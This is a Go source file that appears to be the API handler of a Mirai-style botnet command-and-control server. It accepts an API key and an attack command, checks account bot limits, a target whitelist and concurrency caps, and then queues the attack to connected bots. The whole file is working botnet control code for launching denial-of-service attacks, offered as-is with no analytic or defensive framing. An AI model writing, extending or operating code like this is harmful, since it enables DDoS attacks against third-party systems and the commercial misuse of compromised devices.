package main

import (
	"bufio"
	"context"
	"net"
	"strconv"
	"strings"
	"time"
)

// Api implements the line based API:
//
//	<api_key>|<attack command>\r\n  ->  OK\r\n  or  ERR|<reason>\r\n
//
// The optional "-<count> " prefix in front of the attack command overrides the
// account's default bot count. An optional "@<source> " prefix is reserved for
// admins, exactly as in the original CNC.
type Api struct {
	srv    *Server
	conn   net.Conn
	reader *bufio.Reader
}

func NewApi(srv *Server, conn net.Conn) *Api {
	return &Api{srv: srv, conn: conn, reader: bufio.NewReaderSize(conn, 4096)}
}

func (a *Api) reply(s string) {
	_ = a.srv.writeAll(a.conn, []byte(s))
}

func (a *Api) Handle() {
	if err := a.conn.SetReadDeadline(time.Now().Add(a.srv.cfg.LoginTimeout)); err != nil {
		return
	}
	line, err := readProtocolLine(a.reader, maxLineLen)
	if err != nil {
		a.reply("ERR|Failed reading line\r\n")
		return
	}
	apiKey, cmd, found := strings.Cut(line, "|")
	if !found || apiKey == "" || strings.TrimSpace(cmd) == "" {
		a.reply("ERR|API code invalid\r\n")
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
	valid, userInfo, err := a.srv.db.CheckApiCode(ctx, apiKey)
	cancel()
	if err != nil {
		a.srv.logger.Printf("API key check database error: %v", err)
		a.reply("ERR|Internal database error\r\n")
		return
	}
	if !valid {
		a.reply("ERR|API code invalid\r\n")
		return
	}

	botCount := userInfo.maxBots
	attackCmd := cmd
	botCategory := ""
	if strings.HasPrefix(attackCmd, "-") {
		countSplit := strings.SplitN(attackCmd, " ", 2)
		if len(countSplit) < 2 || strings.TrimSpace(countSplit[1]) == "" {
			a.reply("ERR|Failed parsing botcount\r\n")
			return
		}
		count, err := strconv.Atoi(countSplit[0][1:])
		if err != nil {
			a.reply("ERR|Failed parsing botcount\r\n")
			return
		}
		botCount = count
		attackCmd = countSplit[1]
	}
	if userInfo.admin == 1 && strings.HasPrefix(attackCmd, "@") {
		cataSplit := strings.SplitN(attackCmd, " ", 2)
		if len(cataSplit) < 2 || len(cataSplit[0]) < 2 || strings.TrimSpace(cataSplit[1]) == "" {
			a.reply("ERR|Failed parsing bot category\r\n")
			return
		}
		attackCmd = cataSplit[1]
		botCategory = cataSplit[0][1:]
	}
	if err := validateAttackBotCount(a.srv.cfg, userInfo.maxBots, botCount); err != nil {
		a.reply("ERR|Specified bot count over limit\r\n")
		return
	}

	atk, err := NewAttackWithLimits(attackCmd, userInfo.admin, a.srv.cfg.AttackLimits())
	if err != nil {
		a.reply("ERR|Failed parsing attack command\r\n")
		return
	}
	buf, err := atk.Build()
	if err != nil {
		a.reply("ERR|An unknown error occurred\r\n")
		return
	}

	// Check the whitelist before CanLaunchAttack records history.
	ctx, cancel = context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
	blocked, whitelistErr := a.srv.db.ContainsWhitelistedTargets(ctx, atk)
	cancel()
	if whitelistErr != nil {
		a.srv.logger.Printf("whitelist check failed, blocking API attack: %v", whitelistErr)
		a.reply("ERR|Whitelist check failed\r\n")
		return
	}
	if blocked {
		a.reply("ERR|Attack targetting whitelisted target\r\n")
		return
	}

	release, ok := a.srv.gate.Acquire(time.Duration(atk.Duration) * time.Second)
	if !ok {
		a.reply("ERR|Too many concurrent attacks\r\n")
		return
	}
	ctx, cancel = context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
	can, launchErr := a.srv.db.CanLaunchAttack(ctx, userInfo.username, atk.Duration, attackCmd, botCount, 1)
	cancel()
	if launchErr != nil || !can {
		release()
		if launchErr != nil {
			a.srv.logger.Printf("API CanLaunchAttack error: %v", launchErr)
		}
		a.reply("ERR|Attack cannot be launched\r\n")
		return
	}
	if err := a.srv.clients.QueueBuf(buf, botCount, botCategory); err != nil {
		release()
		a.srv.logger.Printf("API attack queue error: %v", err)
		a.reply("ERR|Attack queue unavailable\r\n")
		return
	}
	a.reply("OK\r\n")
}
